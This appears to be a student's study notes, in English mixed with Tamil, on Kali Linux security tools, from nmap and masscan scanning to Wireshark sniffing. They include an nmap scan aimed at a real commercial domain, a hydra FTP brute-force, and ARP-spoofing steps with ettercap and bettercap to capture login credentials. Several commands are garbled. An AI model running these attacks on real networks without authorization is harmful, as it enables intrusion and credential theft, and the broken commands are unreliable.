# to find the meaning o# f something give whatis in linux [eg: whatis nmap]
# Nmap-Network maper
It is used to scan
Go to linux: 
1.nmap -O meesho.com  [O means- os scan]
2.nmap -A meesho.com  [A means Aggresive]-maximum elathaiyo scan pani all information um kuduko
3.nmap -p 80 192.168.1.0 [80-port number,http odadha] [idhula any ip address kudukalam, ipo idhu yaroda ip ney thearala but down na eruku kamiko]
4.nmap -sV ip  -> to see version
5.nmap -sS 192.168.1.0 [can give any ip, sS - stealth scan ->show service
6.nmap -oN result.txt ip [oN - only for text file] [indha ip address la eruka info txt file ah save airko]
7.nmap -oX result.txt ip [oX - only for xml file] [indha ip address la eruka info txt file ah save airko]
8.nmap -sS --T[0-5] ip [T5 varaiko podalam,T-time] [if it is not comming give T1 or anything]
# Zenmap
To access Zenmap:
sudo apt update
sudo apt upgrade
sudo apt install zenmap
then type in terminal as : zenmap -> target (198.168.0.1) -> select scan in the drop down list
# NetDiscover - to find ip and MAC address
sudo apt update
sudo apt upgrade or sudo apt upgrade && sudo apt install netdiscover
sudo apt install netdiscover

1.sudo netdiscover -r 192.168.0.1/24 
2.sudo netdiscover -r 192.168.0.1-150 -> mela 24 iruku subnet ha, ipo 1-150 poduro, idhula iruka info mato kidaiko
3.sudo netdiscover -i wlan0 -r 10.0.0.0/24 -> to give multiple cables like ethernet, usb cabels
4.sudo netdiscover -r 192.168.0.1/24 -f -> f - to give faster result
5.sudo netdiscover -r 192.168.0.1/24 -s results -> to save output file
# AMASS SCAN - It is an open source
sudo apt install amass

1.amass enum -passive -d meesho.com -> used to give subdomain [d - specifically this domain]
2.To delete unwanted path give : amass enum -active -d -example.com -brute -w /path/to worldlist.txt
# MASSCAN
sudo apt-get install masscan

1.sudo masscan --regress [for registration]
2.sudo masscan -p 80 192.168.29.164 [opening specific port]
3.sudo masscan -p 80,443 192.168.29.164 [to find 2 ports]
4. To scan multiple ports use --ports:
   sudo masscan --ports 1-1024 192.168.29.56 [will show how many ports are stored between them]
# NIKTO - VULNERABLE SCANNER
nikto -h [to seek help]
nikto -H [to find host]
**VULNERABLE WEBSITE : https://testfire.net or vulnweb**
# PING
ping - checks whether the ip address is active or not
sudo hping3 - checks the TCP & IP packets to the network host
# TCPDUMP
1.sudo tcpdump -i eth0 [eth0 - enalam background la odudho , enalam connect aagirkunu kamiko]
2.tcpdump -D [Displays all under tcp dump]
3.sudo tcpdump -i eth0 port 80 -> for seeking particular ports
4.sudo tcpdump -i eth0 -A -v ->allows with the interface
# WIRE SHARK - Shows what is going on in background
red box - used to stop 
**To Run WIRESHARK:**
wireshark then eth0

We have filter below the red box , in that: give
http.request.method=="GET"   -> SPECIFIC HTTP PACKETS
http.request.method=="POST"  -> CAN FIND PASSWORDS
THEN GIVE -> WHICH IS BESIDE
FIREFOX la -> testfire.net la sign in pani username & password kudukano

minimize pani paatha nambha panadhu capture agirko

# NETCAT[nc] - Port scanning tool
 PACKET & PORTS-> yedhu open la irukunu paaka
Version Scanning : nc -v 192.168.29.34 80 -> specific port openla iruka nu paaka
Listening : nc -vnp 4444 if error comes give nc -lvnp 4444
To check if it is opened : nc -v testfire.net 80,443 [80 will open]
                           nc -v testfire.net 443  [443 will open]
# HYDRA - STEALS LOGIN & PASSWORD CREDENTIALS
TO see whether the port is open or not : 
1.cat /proc/sys/net/ipv4/ip_forward
2.echo > 1 /proc/sys/net/ipv4/ip_forward
3.wireshark & then eth0
4.sudo ettercap -G -> etter cap will open , adhukula tick iruko adha click panano
5.nano user.txt then nano pass.txt
6.in ettercap:
host -> scan for host -> host list
target -> current targets
ARP Poisoining ->sniff

Go to Terminal:
hydra -L user.txt -P pass.txt 192.168.29.1 ftp ->targets la ena ip kuduthomo andha ip dha tharano
L->Listening
P->finding Password                   
# OpenVas - Open Vulnerability Assesment Tool
sudo apt update
sudo apt install gvm -y
sudo gvm-setup
sudo gvm-check-setup
sudo gvm-start
sudo gvm-stop
sudo gvm-start ->ip address starting liye kamiko->copy the ip , paste in firefox http://127.0.0.1:9392

sudo runuser -v-gvm -gvmd --create-user=Smile --password='swedha'  [any usrname & pass]
 Administrator->feedstatus->All the status should  be in current  
# BETTERCAP - OPEN SOURCE network , interactive line interface
                
sudo bettercap -iface eth0 
help
net.probe on
net.recon on
net.show
help arp.spoof
set arp.spoof.fullduplex true
set arp.spoof.targets 192.168.29.2
arp.spoof on
net.sniff on

**output**:
testfire.net login panano[username and password linux la visible aago]
                          




